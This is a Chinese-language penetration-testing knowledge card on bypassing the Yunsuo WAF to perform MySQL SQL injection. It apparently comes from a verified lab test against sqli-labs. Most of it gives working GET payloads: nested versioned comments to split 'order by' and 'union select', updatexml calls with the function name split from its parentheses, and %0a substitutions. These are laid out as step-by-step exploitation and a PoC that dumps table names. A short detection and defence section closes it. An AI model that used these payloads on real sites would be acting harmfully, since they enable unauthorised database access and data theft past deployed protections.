---
id: web-generic-sqli-yunsuo-versioned-comment-nested-keyword-split-bypass
title: 云锁 WAF 注入绕过：嵌套版本注释拆分 order by/union select、注释隔开函数名与括号绕过 updatexml 拦截
type: scenario
domain: web
path: web/generic/sqli
technique: yunsuo-versioned-comment-nested-keyword-split-bypass
tags:
- sqli
- mysql
- waf-bypass
- yunsuo
- versioned-comment
- inline-comment
- union
- error-based
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1189
  verified_at: '2026-12-13T21:11:51+08:00'
  notes: 已对照原文及全部12张图片核对；修正updatexml三种写法均触发Incorrect parameter count的表述，img07截图实为作者误拼updatexm回显FUNCTION不存在，img08嵌套写法才是Incorrect parameter count
url: /docs/web/generic/sqli/web-generic-sqli-yunsuo-versioned-comment-nested-keyword-split-bypass/
draft: false
kb_aliases:
- 云锁 WAF 绕过
- bypass 云锁注入
- 嵌套版本注释绕过
- /*!40000/*!30000union*/
- updatexml/*!40000()*/
- 函数名与括号拆分
- 云锁 win_3.1.18.13
---

## 一句话结论

云锁（原文在 win_3.1.18.13 上测试）按「关键字+空白」「函数名+`()`」的邻接模式做正则拦截，但 MySQL 把 `/*!NNNNN ... */` 当可执行代码；把分隔符换成版本注释/换行、把关键字或函数名包进（可嵌套的）版本注释——如 `/*!30000order*//*!30000by*/`、`/*!40000/*!30000union *//*!40000 /*!30000select */`、`updatexml/*!40000()*/`——SQL 语义不变而 WAF 规则不命中，order by、union 与 updatexml 报错注入全部跑通，最终拖出库表名。

## 原理

- **拦截模式**：云锁对 `order by 1`、`union select`、`updatexml()`、`database()` 这类「关键字 + 空白/括号」的连续字面量做正则匹配；文中的 fuzz 显示 `/**/order/**/by` 被拦，说明规则能跨普通注释，但单独出现 `updatexml`、`database` 不带括号时不被拦截——拦截点落在邻接关系上。
- **MySQL 可执行注释可嵌套**：`/*!NNNNN content */` 在服务器版本 ≥ NNNNN 时把 content 当 SQL 执行。`/*!40000/*!30000union */` 外层先执行、内层再执行，WAF 看到的是注释嵌套，MySQL 看到的是 `union`；`/*!30000order*//*!30000by*/` 同理保持 `order by` 语义。
- **函数名与括号拆开**：MySQL 允许函数名与 `(` 之间出现注释/空白，`updatexml/*!40000()*/`、`/*!40000updatexml*/()`、`/*!40000/*!30000updatexml*/()` 都能让函数调用被 MySQL 解析执行，而按 `updatexml(` 整串匹配的规则失效；文中 `updatexml/*!40000()*/` 与 `/*!40000/*!30000updatexml*/()` 实测回显 `Incorrect parameter count in the call to native function 'updatexml'`（`/*!40000updatexml*/()` 的截图 URL 误拼为 `updatexm`，回显 `FUNCTION security.updatexm does not exist`，同样证明版本注释内容被执行）。
- **换行/内联注释代替空格**：`database%0a()`、`user/*!40000*/()`、`version/**/()` 在保持调用的同时拆散关键字；数据提取时把 `%0a` 插进 `group_concat`、`from`、`where` 之间，并可用 `/*!30000%53elect*/`（`%53`=S）把 select 藏进版本注释。
- **联合查询的补充变形**：`union select` 仍被拦时插入 `all`——`/*!40000/*!30000union */ /*!40000all */ /*!40000select */1,user(),3` 成功回显 `root@localhost`；`union` 与 `select` 之间改用 `-- -` 换行注释则仍被拦，说明规则对该位置的换行形态有覆盖。
- **为什么成立**：这是 WAF 与数据库对同一段文本的解析差异——WAF 把版本注释当注释/非法噪声，MySQL 当代码执行；且注释插入改变了关键字与空白、函数名与括号的邻接关系，使正则失去锚点。

## 触发条件

- 目标部署云锁 WAF（原文为免费版 win_3.1.18.13，规则对 SQL 关键字做正则拦截）。
- 存在可回显/可报错的 GET 型 SQL 注入点；后端 MySQL 版本满足所用 `/*!NNNNN */` 阈值（5.x 常用 `/*!30000*/`、`/*!40000*/`）。
- 响应可区分「云锁拦截页」与正常回显/数据库报错（用于逐步调整 payload）。
- 文中环境：php5.45 + apache + 云锁 win_3.1.18.13 + sqli-lab Less-1（Windows Server 2008 R2）。

## 利用步骤

1. 先确认 `and` 未被拦截（文中 `and 1=1` 可用），再用 `id=1' order by 1%23` 确认 order by 被拦。
2. order by 绕过：`id=1' /*!40000/*!30000order*//*!40000/*!30000by*/ 1%23`，逐步改数字判列（拦不拦看是否返回正常行）。
3. union 绕过：`id=-1' /*!40000/*!30000union */ /*!40000/*!30000all */ /*!40000 /*!30000select */1,user(),3%23`，回显 `root@localhost` 即成功；仍被拦时尝试去掉 `all` 或调整注释层级。
4. 报错注入绕过：`updatexml()` 被拦时改用 `and /*!40000/*!30000updatexml*/()` 或 `and updatexml/*!40000()*/` 等，出现 `Incorrect parameter count` 说明函数已执行。
5. 取数据：`id=1' and updatexml/*!40000*/(1,concat(0x7e,(/*!30000select*/ %0agroup_concat(table_name) from%0ainformation_schema.tables%0awhere%0atable_schema="security"),0x7e),1)-- -`；文中返回 `~emails,referers,uagents,users~`。
6. 若 `select` 与后续空白组合被拦，继续在关键字之间加 `%0a`、把关键字包进版本注释（文中 `/*!30000%53elect*/` 可用），按响应逐步收敛。

## PoC

```text
# order by 判列（绕过）
id=1' /*!40000/*!30000order*//*!40000/*!30000by*/ 1%23

# union 联合查询（绕过，回显 root@localhost）
id=-1' /*!40000/*!30000union */ /*!40000/*!30000all */ /*!40000 /*!30000select */1,user(),3%23

# updatexml 函数名与括号拆开（绕过，触发 Incorrect parameter count）
id=1' and /*!40000/*!30000updatexml*/()-- -
id=1' and updatexml/*!40000()*/-- -

# 系统函数括号拆开
user/*!40000*/()     database%0a()     version/**/()

# 报错注入拖表名
id=1' and updatexml/*!40000*/(1,concat(0x7e,(/*!30000select*/ %0agroup_concat(table_name) from%0ainformation_schema.tables%0awhere%0atable_schema="security"),0x7e),1)-- -
# 回显：XPATH syntax error: '~emails,referers,uagents,users~'
```

说明：payload 中的注释层级与换行位置需按目标 WAF 规则逐步调整；仅限授权环境。

## 变体与关联

- [[web-generic-sqli-mysql-union-syntax-mutation-bypass]]：union 侧更全的语法变形合集（group by 判列、中文内敛注释、union distinct/all/join、系统函数别名等），本卡是其「云锁实测」的版本注释/函数括号拆分专项。
- [[web-generic-sqli-mysql-error-payload-syntax-mutation]]：updatexml 被过滤时的其他语法变形（and→or/xor、`!!!` 代空格、make_set/export_set、procedure analyse 等），可与本卡注释拆分组合使用。
- [[web-generic-sqli-versioned-comment-newline-tamper-waf-bypass]]：sqlmap tamper 形态的版本注释+换行绕过，适合自动化批量注入；本卡为手工 GET 实测 payload 集。
- [[web-generic-sqli-ai-waf-mysql-versioned-comment-bypass]]：同一「版本注释解析差异」原理在 AI/语义 WAF 上的应用。
- [[web-generic-sqli-five-position-delimiter-fuzz-waf-bypass]]：针对云锁的两字符分隔符 fuzz 方法论，可先 fuzz 出放行分隔符再用本卡的嵌套注释/括号拆分提权到完整回显。
- 边界：原文只覆盖 GET 型联合/报错注入；作者自述未测试 POST 脏数据与其他 WAF 版本，云锁版本差异可能导致 payload 失效。

## 检测与防御

- **WAF 规则侧**：把 MySQL 可执行注释 `/*!...*/` 的内容按代码归一化后再匹配，而不是当注释跳过；对「函数名 + 注释/空白 + 括号」的组合做归一化；拦截嵌套版本注释与 `%0a` 拆关键字形态。
- **应用侧**：参数化查询/预编译，从根上消除注入；错误回显关闭（避免 XPATH 报错通道）；最小权限数据库账户。
- **检测**：审计 GET 参数中的 `/*!`、`%0a`、`%53` 等编码混合与嵌套注释串、短时间大量 403 后跟随 200 的探测；云锁拦截日志与后端错误日志关联分析。
